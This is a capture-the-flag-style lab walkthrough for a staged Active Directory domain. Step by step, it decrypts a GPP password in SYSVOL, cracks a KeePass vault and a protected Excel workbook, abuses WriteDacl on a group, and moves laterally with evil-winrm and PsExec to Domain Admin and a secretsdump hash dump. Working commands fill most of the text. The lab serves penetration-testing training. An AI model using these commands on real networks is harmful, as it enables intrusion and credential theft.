# Chain 13: Failsafe

> Decrypt the password policy left in SYSVOL, crack the vaults it unlocks, then abuse a group DACL to walk from a finance share to Domain Admin.

**Tags:** AD Enumeration, GPP Passwords, Share Spidering, KeePass Cracking, BloodHound, WriteDacl / DACL Abuse, WinRM Lateral Movement, Office Document Cracking, PsExec, Domain Admin

**Domain:** `hackerblueprint.local` · **Machines:** DC01 (`10.0.2.9`), CLIENT-1, CLIENT-2
**Starting credential:** `dwells : Frankie7!`

> [!note] Setup
> Make sure you've completed the steps in **AD Chain 13 – Setup Guide** before starting this walkthrough. The DC is static at `10.0.2.9`; the two clients use DHCP, so their IPs are written `<CLIENT-1>` and `<CLIENT-2>` throughout.

---

## Attack Flow (overview)

1. `dwells` reads a GPP cpassword in SYSVOL (`Services.xml`) and decrypts it to `svc_deploy : Dalton89-`.
2. As `svc_deploy`, the gated share `\\CLIENT-1\Finance$` becomes readable and holds a KeePass vault (**Vault 1**).
3. Cracking the vault gives `jhicks : Jennifer1!`.
4. `jhicks` has **WriteDacl** on the `Helpdesk` group, and `Helpdesk` is local admin on CLIENT-2. Abuse it to add `jhicks` to `Helpdesk`, making `jhicks` local admin on CLIENT-2.
5. WinRM into CLIENT-2 and pull `C:\IT-Recovery\DA-Recovery.xlsx` (**Vault 2**).
6. Cracking the workbook reveals a hidden sheet with `jkerr : Michael#1`, a Domain Admin.
7. PsExec to DC01 as `jkerr` gives SYSTEM on the DC. **Domain compromised.**

---

## Attack Chain

### Step 0: Host Discovery

The DC is static at `10.0.2.9`; the two clients use DHCP. Sweep the segment to find them. This lists DC01 (Windows Server 2022) and both clients, all in `hackerblueprint.local`. Note the two client IPs — the rest of this document refers to them as `<CLIENT-1>` and `<CLIENT-2>`.

**Kali**
```
netexec smb 10.0.2.0/24
```

Sweeps the whole `/24` over SMB and prints each host's name, OS and domain, identifying the DC and the two clients in one pass.

---

### Step 1: GPP cpassword → svc_deploy

The starting account `dwells` can read SYSVOL. A Group Policy Preference left a service-account password there as a `cpassword`. Microsoft published the AES key, so this decrypts directly, with no cracking.

**Kali — automatic (netexec pulls and decrypts)**
```
netexec smb 10.0.2.9 -u dwells -p 'Frankie7!' -M gpp_password
```

The `gpp_password` module locates the GPP XML in SYSVOL, extracts the `cpassword`, and decrypts it in one step.

**Kali — manual (spider the shares, grep the cpassword, decrypt)**
```
netexec smb 10.0.2.0/24 -u dwells -p 'Frankie7!' --shares \
   -M spider_plus -o DOWNLOAD_FLAG=True OUTPUT_FOLDER=.

grep -ri cpassword
gpp-decrypt 'eJk8D+HoCpRXCM5zdMYaOnp0KE8yqS6OTRPVlSiMI98'
```

`spider_plus` downloads the readable shares (including SYSVOL). `grep -ri cpassword` points straight to the GPP `Services.xml` (service `DeploymentAgent`, accountName `HACKERBLUEPRINT\svc_deploy`), and `gpp-decrypt` on that value returns `Dalton89-`.

**Result:** `svc_deploy : Dalton89-`

> **Tip:** This is `Services.xml`, not `Groups.xml`. The leaked service account does not itself reveal the `Finance$` share, so the re-enumeration in Step 2 still matters.

---

### Step 2: Gated Share → Vault 1 (KeePass)

Re-enumerate shares as `svc_deploy`. `Finance$` was denied to `dwells` but is readable now.

**Kali**
```
netexec smb 10.0.2.0/24 -u 'svc_deploy' -p 'Dalton89-' --shares
```

Lists shares and access per host with the new account — `Finance$` is now readable.

Download the readable shares, then look at what came down:

```
netexec smb 10.0.2.0/24 -u 'svc_deploy' -p 'Dalton89-' --shares \
   -M spider_plus -o DOWNLOAD_FLAG=True OUTPUT_FOLDER=.

tree <CLIENT-1>
```

`Finance$` holds `Database.kdbx`; `Archive$` is a rabbit hole. Crack the vault's master password with john (it autodetects the KeePass format, ~2s):

```
cd <CLIENT-1>/Finance\$
keepass2john Database.kdbx > kp.hash
john --wordlist=/usr/share/wordlists/rockyou.txt kp.hash
```

`keepass2john` converts the `.kdbx` into a crackable hash; john recovers the master password.

**Master password:** `Tigger1!`

The GUI is the simplest way to read the vault. Install KeePassXC if you do not have it, then open the database:

```
sudo apt install keepassxc-full -y
keepassxc Database.kdbx
```

Enter the master password `Tigger1!`. Inside, next to two decoy entries, the "Finance Automation" entry holds `jhicks : Jennifer1!`.

**Result:** `jhicks : Jennifer1!`

---

### Step 3: BloodHound → WriteDacl Abuse

Collect the graph as `jhicks` with netexec, then copy the output zip somewhere easy to upload:

**Kali**
```
netexec ldap 10.0.2.9 -u jhicks -p 'Jennifer1!' --bloodhound \
   --collection All --dns-server 10.0.2.9

cp /root/.nxc/logs/DC01_10.0.2.9_*_bloodhound.zip /tmp
```

netexec collects the graph and writes a zip under `/root/.nxc/logs/`. Copy it to `/tmp`, then upload it in BloodHound.

**Kali — first run only: start BloodHound CE**
```
curl -L https://ghst.ly/getbhce -o docker-compose.yml
docker-compose pull && docker-compose up -d
docker-compose logs bloodhound | grep -i passw
```

Starts the BloodHound CE containers and prints the random admin password from the logs. Then browse to `http://localhost:8080` (8080 must be free) and log in with that password.

In BloodHound, mark `dwells`, `svc_deploy`, and `jhicks` as **Owned** and view the shortest paths from owned principals. The graph is noisy (see **Rabbit Holes**). The one useful edge: `jhicks` has **WriteDacl** on the `Helpdesk` group, and `Helpdesk` is a local Administrator on CLIENT-2. Give `jhicks` control of the group object, then add `jhicks` to it.

Depending on your Kali, the first tool is either `impacket-dacledit` or `dacledit.py`:

```
impacket-dacledit -action write -rights FullControl -principal jhicks \
   -target-dn "CN=Helpdesk,OU=IT,DC=hackerblueprint,DC=local" \
   'hackerblueprint.local/jhicks:Jennifer1!' -dc-ip 10.0.2.9

net rpc group addmem "Helpdesk" jhicks \
   -U 'hackerblueprint.local/jhicks%Jennifer1!' -S 10.0.2.9
```

`dacledit` grants `jhicks` FullControl over the `Helpdesk` group object (this is the WriteDacl abuse); `net rpc group addmem` then adds `jhicks` to the group.

Confirm the membership (`addmem` prints nothing on success):

```
net rpc group members "Helpdesk" \
   -U 'hackerblueprint.local/jhicks%Jennifer1!' -S 10.0.2.9
```

Members now include `HACKERBLUEPRINT\jhicks`. Because `Helpdesk` is local admin on CLIENT-2, `jhicks` now shows `Pwn3d!` on `<CLIENT-2>`.

**Result:** `jhicks` is local admin on CLIENT-2.

> **Tip:** WriteDacl on an object lets you rewrite its ACL to grant yourself any right — here FullControl, which then permits the group add. A group that is "local admin on a host" turns group membership into host admin.

---

### Step 4: Lateral 1 — WinRM to CLIENT-2

**Kali**
```
evil-winrm -i <CLIENT-2> -u jhicks -p 'Jennifer1!'
```

Opens an interactive WinRM shell on CLIENT-2 as `jhicks`, who is now a local admin there.

Pull the recovery workbook from the shell:

**CLIENT-2 (evil-winrm)**
```
download C:\IT-Recovery\DA-Recovery.xlsx
```

`C:\IT-Recovery` is restricted to Administrators and SYSTEM with inheritance off, so this file is unreadable until `jhicks` is a local admin on the box — which Step 3 provides. Admin privileges are confirmed before pulling `DA-Recovery.xlsx`.

---

### Step 5: Vault 2 — the Office Workbook

Extract the hash and crack it with john, which autodetects the Office 2013 format (~7s):

**Kali**
```
office2john DA-Recovery.xlsx > off.hash
john --wordlist=/usr/share/wordlists/rockyou.txt off.hash
```

`office2john` converts the password-protected workbook into a crackable hash; john recovers the open password.

**Password:** `P@ssw0rd`

Open the workbook with `P@ssw0rd` and unhide the hidden sheet (in LibreOffice: **Sheet > Show Sheet**). The visible "Employee Directory" sheet is the decoy; the hidden sheet holds `jkerr : Michael#1`, a member of Domain Admins.

**Result:** `jkerr : Michael#1` (Domain Admin)

> **Tip:** A protected Office file often hides the real secret in a *hidden worksheet*, not the visible one. Always unhide every sheet after cracking the open password.

---

### Step 6: Lateral 2 — PsExec to DC01

**Kali**
```
impacket-psexec 'hackerblueprint.local/jkerr:Michael#1'@10.0.2.9
```

Drops a SYSTEM shell on DC01 using the Domain Admin credential. Read the flag:

**DC01 (SYSTEM shell)**
```
type C:\Users\Administrator\Desktop\proof.txt
```

**Flag:** `hackerblueprint{a1cf5b6af87576abc72048275377d7b1}`

**Optional: dump the domain hashes**
```
impacket-secretsdump 'hackerblueprint.local/jkerr:Michael#1'@10.0.2.9
```

As `jkerr`, netexec SMB shows `Pwn3d!` on DC01 and both clients; `secretsdump` then dumps the full domain. **Domain compromised.**

---

## Rabbit Holes

The graph and the shares contain dead ends. None of them lead anywhere. Recognizing why each one fails is part of the exercise.

| Rabbit hole | Why it fails |
|-------------|--------------|
| `svc_sql` Kerberoast (`MSSQLSvc/dbhost` SPN) | Roastable, but the password is not in rockyou, so the hash never cracks. |
| `svc_legacy` AS-REP roast | Roastable, but the account is disabled. |
| `svc_deploy` ForceChangePassword on `svc_legacy` | A real edge, but the target account is disabled. |
| `rmorgan` in Backup Operators | Looks like an NTDS.dit path, but her credentials are never available anywhere. |
| `dwells` GenericAll on Quarantine OU (via Workstation-Admins) | The OU is empty. |
| `Archive$` share on CLIENT-1 | Readable by `svc_deploy`, but holds only generic documents and a CSV inventory. |
| NETLOGON `map-archive.bat` | References a decommissioned host FILESRV01 and the disabled `svc_legacy`. |
| `svc_monitor` temp password in Description | Description reads `Summer2024! RESET ME`. The account is disabled and the password is fake. |

---

## Key Techniques Used
- SMB subnet sweep for host discovery
- GPP cpassword decryption (`gpp-decrypt`, netexec `gpp_password`)
- Share enumeration and spidering (`spider_plus`) with re-enumeration after each new credential
- KeePass vault cracking (`keepass2john` + john) and GUI reading (KeePassXC)
- BloodHound AD graph enumeration and shortest-path analysis
- WriteDacl abuse on a group object (`dacledit`) + group membership add (`net rpc group addmem`)
- WinRM lateral movement (`evil-winrm`)
- Protected Office workbook cracking (`office2john` + john) and hidden-sheet discovery
- PsExec to a Domain Admin SYSTEM shell on the DC (`impacket-psexec`)
- Full domain hash dump (`impacket-secretsdump`)

## Credentials Collected

| Account | Password/Hash | Source |
|---------|--------------|--------|
| dwells | Frankie7! | Starting credentials |
| svc_deploy | Dalton89- | GPP cpassword in SYSVOL (Services.xml) |
| jhicks | Jennifer1! | KeePass vault on `\\CLIENT-1\Finance$` (Vault 1) |
| jkerr | Michael#1 | Hidden sheet in `DA-Recovery.xlsx` (Vault 2) — Domain Admin |
| Administrator | NTLM hash (via NTDS dump) | secretsdump as jkerr |

---

## Source

![](../Attachments/chain13.pdf)
